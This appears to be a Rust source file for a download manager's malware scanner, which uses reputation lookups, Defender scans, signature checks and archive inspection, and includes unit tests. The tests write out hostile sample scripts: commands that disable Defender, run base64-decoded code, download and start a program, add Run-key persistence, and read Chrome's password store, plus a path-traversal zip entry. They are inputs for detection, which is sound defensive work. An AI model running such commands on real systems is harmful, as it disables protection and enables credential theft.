                    let mut c = cache();
                    let r = c.rep.entry(sha.clone()).or_default();
                    r.vt = Some(*v);
                    r.vt_at = now;
                }
            }
        } else if cached.vt.is_some() {
            run.vt_cached += 1;
        }
        let fr = &mut files[i];
        match mb {
            Some(Some(name)) => {
                run.mb_hits += 1;
                fr.findings.push(f("bad", 100, format!("MalwareBazaar: known malware ({name})")));
                fr.verdict = "malicious".into();
            }
            Some(None) => fr.findings.push(f("info", 0, "MalwareBazaar: not in its malware database")),
            None => {}
        }
        match vt {
            Some(Some((bad, _, total))) if bad >= 3 => {
                run.vt_hits += 1;
                fr.findings.push(f("bad", 60, format!("VirusTotal: {bad} of {total} antivirus engines flag it as malicious")));
                fr.verdict = "malicious".into();
            }
            Some(Some((bad, sus, total))) if bad + sus > 0 => fr.findings.push(f("warn", 12 * (bad + sus).min(2) as u32, format!("VirusTotal: {} of {total} engines flag it (could be a false alarm)", bad + sus))),
            Some(Some((_, _, total))) => fr.findings.push(f("good", 0, format!("VirusTotal: none of {total} antivirus engines flag it"))),
            Some(None) => fr.findings.push(f("info", 3, "VirusTotal hasn't seen this file before (rare files are more often new or custom-made)")),
            None => {}
        }
    }
    run
}

// ---------------------------------------------------------------- Defender

#[derive(Serialize, Clone, Debug, Default)]
#[serde(rename_all = "camelCase")]
pub struct DefenderHealth {
    /// Defender's own scanner is installed and answering.
    pub available: bool,
    pub enabled: bool,
    pub realtime: bool,
    /// Age of the virus definitions in days (-1 if unknown).
    pub definitions_age: i64,
}

static HEALTH: OnceLock<Mutex<Option<(Instant, DefenderHealth)>>> = OnceLock::new();

#[cfg(windows)]
fn read_health() -> DefenderHealth {
    use base64::Engine;
    use std::os::windows::process::CommandExt;
    let script = "$s = Get-MpComputerStatus; [Console]::Out.Write([string]$s.AMServiceEnabled + '|' + [string]$s.AntivirusEnabled + '|' + [string]$s.RealTimeProtectionEnabled + '|' + [string]$s.AntivirusSignatureAge)";
    let utf16: Vec<u8> = script.encode_utf16().flat_map(|c| c.to_le_bytes()).collect();
    let o = std::process::Command::new("powershell.exe")
        .args(["-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-EncodedCommand", &base64::engine::general_purpose::STANDARD.encode(utf16)])
        .env_remove("PSModulePath")
        .creation_flags(0x0800_0000)
        .output();
    let text = o.map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string()).unwrap_or_default();
    let p: Vec<&str> = text.split('|').collect();
    if p.len() < 4 {
        return DefenderHealth { available: false, definitions_age: -1, ..Default::default() };
    }
    let t = |s: &str| s.eq_ignore_ascii_case("true");
    DefenderHealth { available: true, enabled: t(p[0]) && t(p[1]), realtime: t(p[2]), definitions_age: p[3].trim().parse().unwrap_or(-1) }
}

#[cfg(not(windows))]
fn read_health() -> DefenderHealth {
    DefenderHealth { definitions_age: -1, ..Default::default() }
}

/// Defender's state, checked at most every 30 minutes.
pub fn defender_health() -> DefenderHealth {
    let cell = HEALTH.get_or_init(Default::default);
    if let Some((t, h)) = cell.lock().as_ref() {
        if t.elapsed() < Duration::from_secs(1800) {
            return h.clone();
        }
    }
    let h = read_health();
    *cell.lock() = Some((Instant::now(), h.clone()));
    h
}

/// Defender scan that can be cancelled. ("clean" | "threat" | "unavailable" | "cancelled", threats)
#[cfg(windows)]
fn defender_scan(path: &Path, ctl: &Ctl) -> (String, Vec<String>) {
    use std::io::Read;
    use std::os::windows::process::CommandExt;
    let Some(exe) = safety::defender_exe() else { return ("unavailable".into(), vec![]) };
    let child = std::process::Command::new(exe)
        .args(["-Scan", "-ScanType", "3", "-DisableRemediation", "-File"])
        .arg(path)
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::null())
        .creation_flags(0x0800_0000)
        .spawn();
    let Ok(mut child) = child else { return ("unavailable".into(), vec![]) };
    let mut stdout = child.stdout.take();
    let reader = std::thread::spawn(move || {
        let mut s = String::new();
        if let Some(o) = stdout.as_mut() {
            let _ = o.read_to_string(&mut s);
        }
        s
    });
    let code = loop {
        if ctl.cancelled() {
            let _ = child.kill();
            let _ = child.wait();
            return ("cancelled".into(), vec![]);
        }
        match child.try_wait() {
            Ok(Some(st)) => break st.code(),
            Ok(None) => std::thread::sleep(Duration::from_millis(250)),
            Err(_) => return ("unavailable".into(), vec![]),
        }
    };
    let text = reader.join().unwrap_or_default();
    let threats: Vec<String> = text
        .lines()
        .filter_map(|l| l.trim().strip_prefix("Threat").and_then(|r| r.trim_start().strip_prefix(':')).map(|t| t.trim().to_string()))
        .filter(|t| !t.is_empty())
        .collect();
    match code {
        Some(0) => ("clean".into(), vec![]),
        Some(2) => ("threat".into(), threats),
        _ if !threats.is_empty() => ("threat".into(), threats),
        _ => ("unavailable".into(), vec![]),
    }
}

#[cfg(not(windows))]
fn defender_scan(_path: &Path, _ctl: &Ctl) -> (String, Vec<String>) {
    ("unavailable".into(), vec![])
}

// ---------------------------------------------------------------- the whole download

fn walk(dir: &Path, cap: usize) -> (Vec<PathBuf>, bool) {
    let mut out = Vec::new();
    let mut stack = vec![dir.to_path_buf()];
    while let Some(d) = stack.pop() {
        let Ok(rd) = std::fs::read_dir(&d) else { continue };
        for e in rd.flatten() {
            let Ok(t) = e.file_type() else { continue };
            if t.is_dir() {
                stack.push(e.path());
            } else if t.is_file() {
                out.push(e.path());
                if out.len() >= cap {
                    return (out, true);
                }
            }
        }
    }
    (out, false)
}

pub struct Options {
    /// Hash and look up programs, look inside archives in depth, read scripts.
    pub deep: bool,
    pub defender: bool,
    pub vt_key: String,
    pub mb_key: String,
    pub threads: usize,
}

impl Options {
    pub fn from_settings() -> Options {
        let s = crate::settings::get();
        Options {
            deep: s.safety_thorough,
            defender: s.safety_defender,
            vt_key: crate::secret::open(&s.vt_key),
            mb_key: crate::secret::open(&s.mb_key),
            threads: (s.safety_threads as usize).clamp(1, 16),
        }
    }
}

/// Scans a finished file or folder. `link` holds what was already known about its link.
/// Blocking: runs on a worker thread.
pub fn scan(path: &Path, name: &str, link: Vec<Finding>, opts: &Options, ctl: &Ctl) -> Report {
    let started = Instant::now();
    let is_dir = path.is_dir();
    if !path.exists() {
        let mut r = Report::build("file", vec![f("warn", 0, "The file isn't there any more, so it couldn't be scanned")], None);
        r.verdict = "failed".into();
        return r;
    }
    let (list, capped) = if is_dir { walk(path, 500_000) } else { (vec![path.to_path_buf()], false) };
    ctl.total.store(list.len() as u64, Ordering::Relaxed);
    // Cheap pass over every file: name, real type and class. Then programs, scripts and
    // archives get the deep checks, most dangerous first.
    let rel = |p: &Path| if is_dir { p.strip_prefix(path).unwrap_or(p).to_string_lossy().replace('\\', "/") } else { name.to_string() };
    let mut order: Vec<(u8, usize)> = list
        .iter()
        .enumerate()
        .map(|(i, p)| {
            let n = p.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default();
            (rank(class(&n, &safety::read_head(p))), i)
        })
        .collect();
    order.sort();
    let risky_total = order.iter().filter(|(r, _)| *r < 4).count();
    let next = AtomicUsize::new(0);
    let results: Mutex<Vec<(usize, FileResult, Vec<FileResult>, bool)>> = Mutex::new(Vec::new());
    let threads = opts.threads.min(order.len().max(1));
    std::thread::scope(|s| {
        for _ in 0..threads {
            s.spawn(|| loop {
                if ctl.cancelled() {
                    return;
                }
                let k = next.fetch_add(1, Ordering::Relaxed);
                let Some((r, i)) = order.get(k).copied() else { return };
                let p = &list[i];
                // Past the cap, the rest only get the cheap checks.
                let deep = opts.deep && r < 4 && k < DEEP_MAX;
                let (fr, inner, partial) = if r < 4 && k >= DEEP_MAX { check_file(p, &rel(p), false) } else { check_file(p, &rel(p), deep) };
                results.lock().push((i, fr, inner, partial));
                ctl.done.fetch_add(1, Ordering::Relaxed);
            });
        }
    });
    let cancelled = ctl.cancelled();
    let mut rows = results.into_inner();
    rows.sort_by_key(|r| r.0);
    let checked = rows.len() as u64;
    let mut partial = capped || cancelled || risky_total > DEEP_MAX;
    let mut files: Vec<FileResult> = Vec::new();
    let mut by_path: HashMap<PathBuf, usize> = HashMap::new();
    for (i, fr, inner, p) in rows {
        partial |= p;
        if fr.kind != "other" || fr.findings.iter().any(|x| x.level == "warn" || x.level == "bad") || !is_dir {
            by_path.insert(list[i].clone(), files.len());
            files.push(fr);
        }
        files.extend(inner);
    }
    let mut scanners: Vec<Scanner> = Vec::new();
    scanners.push(scanner("File checks", if cancelled { "partial" } else { "ok" }, format!("{checked} of {} file{} checked{}", list.len(), if list.len() == 1 { "" } else { "s" }, if capped { " (too many files: the rest weren't listed)" } else { "" })));
    // Signatures for Windows programs and installers.
    let progs: Vec<PathBuf> = by_path.iter().filter(|(p, i)| files[**i].kind == "program" && matches!(safety::sniff(&safety::read_head(p)), "exe" | "ole")).map(|(p, _)| p.clone()).take(400).collect();
    if !progs.is_empty() && !cancelled {
        let sigs = signatures(&progs);
        let valid = sigs.values().filter(|(s, _)| s == "Valid").count();
        for (p, (st, signer)) in &sigs {
            if let Some(i) = by_path.get(p) {
                files[*i].signature = st.clone();
                files[*i].signer = signer.clone();
                if let Some(x) = signature_finding(st, signer) {
                    files[*i].findings.push(x);
                }
            }
        }
        scanners.push(if sigs.is_empty() && cfg!(windows) {
            scanner("Digital signatures", "failed", "Windows didn't answer")
        } else {
            scanner("Digital signatures", "ok", format!("{valid} of {} program{} signed", progs.len(), if progs.len() == 1 { "" } else { "s" }))
        });
    }
    // Reputation by hash.
    if opts.deep && !cancelled && (!opts.vt_key.is_empty() || !opts.mb_key.is_empty()) {
        let run = reputation(&mut files, &opts.vt_key, &opts.mb_key, ctl);
        if !opts.mb_key.is_empty() {
            scanners.push(if !run.mb_error.is_empty() {
                partial = true;
                scanner("MalwareBazaar", "failed", run.mb_error.clone())
            } else {
                scanner("MalwareBazaar", if run.mb_hits > 0 { "found" } else { "ok" }, format!("{} looked up, {} from cache{}", run.mb_asked, run.mb_cached, if run.mb_hits > 0 { format!(" · {} known malware", run.mb_hits) } else { String::new() }))
            });
        }
        if !opts.vt_key.is_empty() {
            scanners.push(if !run.vt_error.is_empty() {
                partial = true;
                scanner("VirusTotal", "failed", run.vt_error.clone())
            } else {
                if run.vt_skipped > 0 {
                    partial = true;
                }
                scanner(
                    "VirusTotal",
                    if run.vt_hits > 0 { "found" } else if run.vt_skipped > 0 { "partial" } else { "ok" },
                    format!(
                        "{} looked up, {} from cache{}{}",
                        run.vt_asked,
                        run.vt_cached,
                        if run.vt_skipped > 0 { format!(" · {} not looked up (free plan limit)", run.vt_skipped) } else { String::new() },
                        if run.vt_hits > 0 { format!(" · {} flagged", run.vt_hits) } else { String::new() }
                    ),
                )
            });
        }
    } else if opts.vt_key.is_empty() && opts.mb_key.is_empty() {
        scanners.push(scanner("Reputation lookups", "off", "Add a free MalwareBazaar or VirusTotal key in Settings → Safety"));
    }
    // Defender, on the whole download at once.
    let mut defender = String::new();
    let mut threats = Vec::new();
    if opts.defender && !cancelled {
        let health = defender_health();
        let (d, t) = defender_scan(path, ctl);
        defender = d;
        threats = t;
        let age = if health.definitions_age >= 0 { format!(" · definitions {} day{} old", health.definitions_age, if health.definitions_age == 1 { "" } else { "s" }) } else { String::new() };
        scanners.push(match defender.as_str() {
            "clean" => scanner("Microsoft Defender", "ok", format!("Scanned, nothing found{age}")),
            "threat" => scanner("Microsoft Defender", "found", if threats.is_empty() { "Found a threat".to_string() } else { threats.join(", ") }),
            "cancelled" => scanner("Microsoft Defender", "partial", "Stopped"),
            _ => {
                partial = true;
                scanner("Microsoft Defender", "failed", "Couldn't scan (another antivirus may be in charge)")
            }
        });
        if health.available && (!health.enabled || !health.realtime) {
            scanners.push(scanner("Defender protection", "failed", if !health.enabled { "Defender is turned off" } else { "Real-time protection is off" }));
        } else if health.definitions_age > 7 {
            scanners.push(scanner("Defender protection", "failed", format!("Virus definitions are {} days old: update Windows", health.definitions_age)));
        }
    } else if !opts.defender {
        scanners.push(scanner("Microsoft Defender", "off", "Turned off in Settings → Safety"));
    }
    if cancelled {
        scanners.push(scanner("Scan", "partial", "Stopped before it finished"));
    }
    set_verdicts(&mut files);
    let mut r = summary(name, is_dir, link, &files, defender.as_str(), &threats, partial);
    r.defender = defender;
    r.scanners = scanners;
    r.files = files;
    r.files_total = list.len() as u64;
    r.files_checked = checked;
    r.duration_ms = started.elapsed().as_millis() as u64;
    if !is_dir {
        r.sha256 = r.files.first().map(|x| x.sha256.clone()).unwrap_or_default();
    }
    save_cache();
    r
}

/// Each file's own verdict (reputation answers may already have set "malicious").
fn set_verdicts(files: &mut [FileResult]) {
    for fr in files.iter_mut() {
        if fr.verdict.is_empty() {
            fr.verdict = if fr.findings.iter().any(|x| x.level == "bad") {
                "suspicious".into()
            } else if matches!(fr.kind.as_str(), "program" | "script") && fr.signature != "Valid" && !fr.findings.iter().any(|x| x.text.starts_with("VirusTotal: none")) {
                "unknown".into()
            } else {
                "clean".into()
            };
        }
    }
}

/// The grade and verdict from the per-file results.
fn summary(name: &str, is_dir: bool, link: Vec<Finding>, files: &[FileResult], defender: &str, threats: &[String], partial: bool) -> Report {
    let mut out = link;
    out.retain(|x| !x.text.contains("checked after it downloads"));
    let mut cap: Option<u32> = None;
    let files = files.to_vec();
    let malicious = defender == "threat" || files.iter().any(|x| x.verdict == "malicious");
    if !is_dir {
        // One file: its own findings, as before.
        if let Some(fr) = files.first() {
            let e = safety::ext(name);
            if safety::is_program(&e) {
                let signed = fr.signature == "Valid";
                out.push(f(if signed { "info" } else { "warn" }, if signed { 8 } else { 22 }, format!("A .{e} file is a program or script: it can change your PC. Only run it if you trust where it came from")));
            }
            out.extend(fr.findings.iter().cloned());
        }
    } else {
        let programs: Vec<&FileResult> = files.iter().filter(|x| x.kind == "program" && !x.path.contains(" › ")).collect();
        if !programs.is_empty() {
            let signed = programs.iter().filter(|x| x.signature == "Valid").count();
            let names: Vec<String> = programs.iter().take(3).map(|x| x.path.rsplit('/').next().unwrap_or(&x.path).to_string()).collect();
            out.push(f("warn", if signed == programs.len() { 6 } else { 15 }, format!("Contains {} program{} ({}{}){}", programs.len(), if programs.len() == 1 { "" } else { "s" }, names.join(", "), if programs.len() > 3 { ", …" } else { "" }, if signed > 0 { format!(" · {signed} signed") } else { String::new() })));
        } else {
            out.push(f("good", 0, "No programs among the files"));
        }
        // The flagged files, worst first (a few of each, then a count).
        let mut flagged: Vec<(&FileResult, &Finding)> = files.iter().flat_map(|fr| fr.findings.iter().filter(|x| x.level == "bad" || (x.level == "warn" && x.points >= 15 && !x.text.starts_with("Not digitally signed"))).map(move |x| (fr, x))).collect();
        flagged.sort_by_key(|(_, x)| (x.level != "bad", std::cmp::Reverse(x.points)));
        for (fr, x) in flagged.iter().take(8) {
            let short = fr.path.rsplit('/').next().unwrap_or(&fr.path);
            out.push(f(&x.level, x.points, format!("{short}: {}", x.text)));
        }
        if flagged.len() > 8 {
            out.push(f("warn", 0, format!("…and {} more findings in the file list", flagged.len() - 8)));
        }
    }
    match defender {
        "clean" => out.push(f("good", 0, "Windows Defender scanned it and found nothing")),
        "threat" => {
            let what = if threats.is_empty() { "a threat".to_string() } else { threats.join(", ") };
            out.push(f("bad", 100, format!("Windows Defender found {what}")));
        }
        "unavailable" => out.push(f("info", 0, "Windows Defender couldn't scan it here (another antivirus may be in charge)")),
        _ => {}
    }
    if out.iter().any(|x| x.level == "bad" && (x.text.contains("disguised") || x.text.contains("Disguised"))) {
        cap = Some(15);
    }
    if malicious {
        cap = Some(5);
    }
    let mut r = Report::build("file", out, cap);
    let unknown = files.iter().any(|x| x.verdict == "unknown");
    r.verdict = if malicious {
        "malicious"
    } else if files.iter().any(|x| x.verdict == "suspicious") || r.findings.iter().any(|x| x.level == "bad") {
        "suspicious"
    } else if partial {
        "partial"
    } else if unknown {
        "unknown"
    } else {
        "clean"
    }
    .into();
    r
}

/// Adds the scan of files extracted from the download to its report.
pub fn merge_extracted(main: &Report, extra: &Report) -> Report {
    let order = |v: &str| match v {
        "malicious" => 0,
        "suspicious" => 1,
        "failed" => 2,
        "partial" => 3,
        "unknown" => 4,
        _ => 5,
    };
    let mut findings = main.findings.clone();
    for x in &extra.findings {
        if x.level == "bad" || x.level == "warn" {
            findings.push(f(&x.level, x.points, format!("After extracting: {}", x.text)));
        }
    }
    let cap = if extra.verdict == "malicious" || main.verdict == "malicious" { Some(5) } else { None };
    let mut r = Report::build("file", findings, cap);
    r.verdict = if order(&extra.verdict) < order(&main.verdict) { extra.verdict.clone() } else { main.verdict.clone() };
    r.defender = if extra.defender == "threat" { "threat".into() } else { main.defender.clone() };
    r.scanners = main.scanners.clone();
    for s in &extra.scanners {
        r.scanners.push(Scanner { name: format!("{} (extracted)", s.name), ..s.clone() });
    }
    r.files = main.files.clone();
    r.files.extend(extra.files.iter().map(|x| FileResult { path: format!("Extracted/{}", x.path), ..x.clone() }));
    r.files_total = main.files_total + extra.files_total;
    r.files_checked = main.files_checked + extra.files_checked;
    r.duration_ms = main.duration_ms + extra.duration_ms;
    r.sha256 = main.sha256.clone();
    r.extracted = true;
    r
}

/// The report as plain text, for saving or sharing.
pub fn export_text(name: &str, r: &Report) -> String {
    let label = verdict_label(&r.verdict);
    let mut s = format!("Haul security report\r\n{name}\r\nChecked {}\r\n\r\nResult: {label} · grade {} ({}/100)\r\n", chrono::DateTime::from_timestamp(r.checked_at, 0).map(|d| d.format("%Y-%m-%d %H:%M UTC").to_string()).unwrap_or_default(), r.grade, r.score);
    s += "No scanner can promise a file is safe; this is what Haul's checks found.\r\n";
    if !r.sha256.is_empty() {
        s += &format!("SHA-256: {}\r\n", r.sha256);
    }
    s += &format!("Files: {} of {} checked · took {:.1}s\r\n\r\nScanners\r\n", r.files_checked, r.files_total, r.duration_ms as f64 / 1000.0);
    for x in &r.scanners {
        s += &format!("  {:<22} {:<8} {}\r\n", x.name, x.status, x.detail);
    }
    s += "\r\nFindings\r\n";
    for x in &r.findings {
        s += &format!("  [{}] {}\r\n", x.level, x.text);
    }
    if !r.files.is_empty() {
        s += "\r\nFiles\r\n";
        for fr in &r.files {
            s += &format!("  {} · {} · {}{}\r\n", fr.path, fr.kind, fr.verdict, if fr.sha256.is_empty() { String::new() } else { format!(" · {}", fr.sha256) });
            if !fr.signature.is_empty() {
                s += &format!("      signature: {}{}\r\n", fr.signature, if fr.signer.is_empty() { String::new() } else { format!(" ({})", fr.signer) });
            }
            for x in &fr.findings {
                s += &format!("      [{}] {}\r\n", x.level, x.text);
            }
        }
    }
    s
}

pub fn verdict_label(v: &str) -> &'static str {
    match v {
        "malicious" => "Malicious",
        "suspicious" => "Suspicious",
        "unknown" => "Unknown",
        "partial" => "Partly scanned",
        "failed" => "Scan failed",
        "clean" => "No threats found",
        _ => "Not scanned",
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn opts() -> Options {
        Options { deep: true, defender: false, vt_key: String::new(), mb_key: String::new(), threads: 4 }
    }

    fn tmp(tag: &str) -> PathBuf {
        let d = std::env::temp_dir().join(format!("haul-deep-{tag}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        d
    }

    #[test]
    fn reads_scripts() {
        let bad = script_findings("x.ps1", b"Set-MpPreference -DisableRealtimeMonitoring $true; IEX ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($a)))");
        assert!(bad.iter().any(|x| x.text.contains("Defender")), "{bad:?}");
        assert!(bad.iter().any(|x| x.text.contains("Decodes hidden code")));
        let enc = script_findings("run.bat", format!("powershell -nop -w hidden -enc {}", "A".repeat(120)).as_bytes());
        assert!(enc.iter().any(|x| x.text.contains("encoded PowerShell")), "{enc:?}");
        let dl = script_findings("a.ps1", b"(New-Object Net.WebClient).DownloadFile('http://x/a.exe', $p); Start-Process $p");
        assert!(dl.iter().any(|x| x.text.contains("Downloads something") && x.level == "warn"));
        let steal = script_findings("s.js", b"var p = env + '\\\\Google\\\\Chrome\\\\User Data\\\\Default\\\\Login Data';");
        assert!(steal.iter().any(|x| x.text.contains("browser passwords")));
        let persist = script_findings("p.cmd", b"reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d c:\\x.exe");
        assert!(persist.iter().any(|x| x.text.contains("run automatically")));
        // UTF-16 PowerShell file.
        let wide: Vec<u8> = "\u{feff}Add-MpPreference -ExclusionPath C:\\".encode_utf16().flat_map(|c| c.to_le_bytes()).collect();
        assert!(script_findings("w.ps1", &wide).iter().any(|x| x.level == "bad"));
        // An ordinary script stays quiet.
        let ok = script_findings("build.bat", b"@echo off\r\necho Building...\r\ncargo build --release\r\n");
        assert!(ok.is_empty(), "{ok:?}");
        // A shortcut that runs PowerShell.
        let mut lnk = b"L\0\0\0".to_vec();
        lnk.extend("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -w hidden".encode_utf16().flat_map(|c| c.to_le_bytes()));
        assert!(script_findings("Invoice.pdf.lnk", &lnk).iter().any(|x| x.text.contains("powershell")));
    }

    #[test]
    fn scans_torrent_folders_per_file() {
        let d = tmp("folder");
        std::fs::create_dir_all(d.join("Movie/Extras")).unwrap();
        std::fs::write(d.join("Movie/movie.mkv"), b"\x1a\x45\xdf\xa3 video").unwrap();
        std::fs::write(d.join("Movie/Extras/poster.jpg.exe"), b"MZ\x90\x00 program").unwrap();
        std::fs::write(d.join("Movie/Extras/sample.mp4"), b"MZ\x90\x00 also a program").unwrap();
        std::fs::write(d.join("Movie/install.ps1"), b"Add-MpPreference -ExclusionPath $env:TEMP").unwrap();
        let ctl = Ctl::default();
        let r = scan(&d.join("Movie"), "Movie", vec![], &opts(), &ctl);
        assert_eq!(r.files_total, 4);
        assert_eq!(r.files_checked, 4);
        assert_eq!(r.verdict, "suspicious", "{r:#?}");
        let sample = r.files.iter().find(|x| x.path == "Extras/sample.mp4").expect("disguised mp4 listed");
        assert_eq!(sample.verdict, "suspicious");
        assert!(r.files.iter().any(|x| x.path == "Extras/poster.jpg.exe" && x.verdict == "suspicious" && x.sha256.len() == 64));
        assert!(r.files.iter().any(|x| x.path == "install.ps1" && x.findings.iter().any(|f| f.text.contains("Defender"))));
        assert!(!r.files.iter().any(|x| x.path == "movie.mkv"), "plain files aren't listed");
        assert!(r.findings.iter().any(|x| x.text.starts_with("sample.mp4:")));
        assert!(r.score <= 45);
    }

    #[test]
    fn looks_inside_nested_archives() {
        let d = tmp("nested");
        let mut inner = Vec::new();
        {
            let mut z = zip::ZipWriter::new(std::io::Cursor::new(&mut inner));
            let o: zip::write::SimpleFileOptions = Default::default();
            z.start_file("setup.ps1", o).unwrap();
            std::io::Write::write_all(&mut z, b"Set-MpPreference -DisableRealtimeMonitoring $true").unwrap();
            z.start_file("../../evil.dll", o).unwrap();
            std::io::Write::write_all(&mut z, b"MZ").unwrap();
            z.finish().unwrap();
        }
        let outer = d.join("pack.zip");
        {
            let mut z = zip::ZipWriter::new(std::fs::File::create(&outer).unwrap());
            let o: zip::write::SimpleFileOptions = Default::default();
            z.start_file("readme.txt", o).unwrap();
            z.start_file("data/inner.zip", o).unwrap();
            std::io::Write::write_all(&mut z, &inner).unwrap();
            z.finish().unwrap();
        }
        let r = scan(&outer, "pack.zip", vec![], &opts(), &Ctl::default());
        assert_eq!(r.verdict, "suspicious", "{r:#?}");
        assert!(r.files.iter().any(|x| x.path == "pack.zip › data/inner.zip › setup.ps1" && x.verdict == "suspicious"), "{:#?}", r.files);
        let nested = r.files.iter().find(|x| x.path == "pack.zip › data/inner.zip").unwrap();
        assert!(nested.findings.iter().any(|x| x.text.contains("outside the folder")), "{nested:#?}");
    }

    #[test]
    fn flags_passwords_and_marks_partial() {
        let d = tmp("enc");
        let p = d.join("locked.zip");
        {
            let mut z = zip::ZipWriter::new(std::fs::File::create(&p).unwrap());
            use zip::unstable::write::FileOptionsExt;
            let o = zip::write::SimpleFileOptions::default().with_deprecated_encryption(b"pw").unwrap();
            z.start_file("game.exe", o).unwrap();
            std::io::Write::write_all(&mut z, b"MZ program").unwrap();
            z.finish().unwrap();
        }
        let r = scan(&p, "locked.zip", vec![], &opts(), &Ctl::default());
        assert!(r.findings.iter().any(|x| x.text.contains("Password-protected")), "{r:#?}");
        assert_eq!(r.verdict, "partial");
    }

    #[test]
    fn clean_unknown_cancelled_and_missing() {
        let d = tmp("plain");
        let png = d.join("a.png");
        std::fs::write(&png, b"\x89PNG\r\n\x1a\n....").unwrap();
        let r = scan(&png, "a.png", vec![], &opts(), &Ctl::default());
        assert_eq!(r.verdict, "clean", "{r:#?}");
        assert_eq!(r.grade, "A");
        // An unsigned program nobody vouched for is never "clean".
        let exe = d.join("tool.exe");
        std::fs::write(&exe, b"MZ\x90\x00 program").unwrap();
        let r = scan(&exe, "tool.exe", vec![], &opts(), &Ctl::default());
        assert_eq!(r.verdict, "unknown", "{r:#?}");
        assert_eq!(r.sha256.len(), 64);
        // Cancelled before it starts.
        let ctl = Ctl::default();
        ctl.cancel.store(true, Ordering::Relaxed);
        let r = scan(&d, "plain", vec![], &opts(), &ctl);
        assert_eq!(r.verdict, "partial");
        let r = scan(&d.join("gone.exe"), "gone.exe", vec![], &opts(), &Ctl::default());
        assert_eq!(r.verdict, "failed");
        let text = export_text("tool.exe", &r);
        assert!(text.contains("Scan failed"));
    }

    #[test]
    fn reads_reputation_answers() {
        let v: serde_json::Value = serde_json::from_str(r#"{"data":{"attributes":{"last_analysis_stats":{"malicious":41,"suspicious":1,"harmless":0,"undetected":20}}}}"#).unwrap();
        assert_eq!(parse_vt(&v), (41, 1, 62));
        let mb: serde_json::Value = serde_json::from_str(r#"{"query_status":"ok","data":[{"sha256_hash":"x","signature":"AgentTesla"}]}"#).unwrap();
        assert_eq!(parse_mb(&mb), Answer::Known("AgentTesla".into()));
        assert_eq!(parse_mb(&serde_json::json!({"query_status":"hash_not_found"})), Answer::NotSeen);
        assert!(matches!(parse_mb(&serde_json::json!({"query_status":"unknown_auth_key"})), Answer::Failed(_)));
        assert!(matches!(parse_mb(&serde_json::Value::Null), Answer::Failed(_)));
        // A file VirusTotal flags is malicious whatever else was found.
        let mut files = vec![FileResult { path: "a.exe".into(), kind: "program".into(), sha256: "ab".repeat(32), ..Default::default() }];
        cache().rep.insert("ab".repeat(32), Rep { vt: Some(Some((30, 0, 70))), vt_at: chrono::Utc::now().timestamp(), ..Default::default() });
        let run = reputation(&mut files, "key", "", &Ctl::default());
        assert_eq!(run.vt_cached, 1);
        assert_eq!(files[0].verdict, "malicious");
        set_verdicts(&mut files);
        let r = summary("a.exe", false, vec![], &files, "", &[], false);
        assert_eq!(r.verdict, "malicious");
        assert_eq!(r.grade, "F");
    }

    #[test]
    fn merges_extracted_results() {
        let mut a = Report::build("file", vec![], None);
        a.verdict = "clean".into();
        let mut b = Report::build("file", vec![f("bad", 50, "x.exe: disguised")], None);
        b.verdict = "suspicious".into();
        b.files = vec![FileResult { path: "x.exe".into(), ..Default::default() }];
        let m = merge_extracted(&a, &b);
        assert_eq!(m.verdict, "suspicious");
        assert!(m.extracted);
        assert_eq!(m.files[0].path, "Extracted/x.exe");
        assert!(m.findings.iter().any(|x| x.text.starts_with("After extracting:")));
    }
}

/// On Windows CI (HAUL_TEST_NET=1): Defender finds the harmless EICAR test file, signatures in bulk.
#[cfg(all(test, windows))]
mod real {
    use super::*;

    #[test]
    fn real_deepscan_windows() {
        if std::env::var("HAUL_TEST_NET").is_err() {
            return;
        }
        let sys = PathBuf::from(std::env::var("SystemRoot").unwrap()).join("System32");
        let sigs = signatures(&[sys.join("notepad.exe"), sys.join("cmd.exe")]);
        println!("signatures: {sigs:?}");
        assert!(sigs.values().all(|(s, _)| s == "Valid"), "{sigs:?}");
        let h = defender_health();
        println!("defender health: {h:?}");
        // EICAR: the standard harmless antivirus test string (split so this file isn't flagged).
        let d = std::env::temp_dir().join(format!("haul-eicar-{}", std::process::id()));
        std::fs::create_dir_all(&d).unwrap();
        let eicar = d.join("eicar.com");
        let text = [r"X5O!P%@AP[4\PZX54(P^)7CC)7}$", r"EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"].concat();
        if std::fs::write(&eicar, text).is_err() || !eicar.exists() {
            println!("Defender removed the EICAR file as soon as it was written: real-time protection works");
            return;
        }
        let o = Options { deep: true, defender: true, vt_key: String::new(), mb_key: String::new(), threads: 2 };
        let r = scan(&d, "eicar", vec![], &o, &Ctl::default());
        println!("{}", export_text("eicar", &r));
        if r.defender != "unavailable" {
            assert_eq!(r.verdict, "malicious", "Defender should flag EICAR");
        }
    }
}
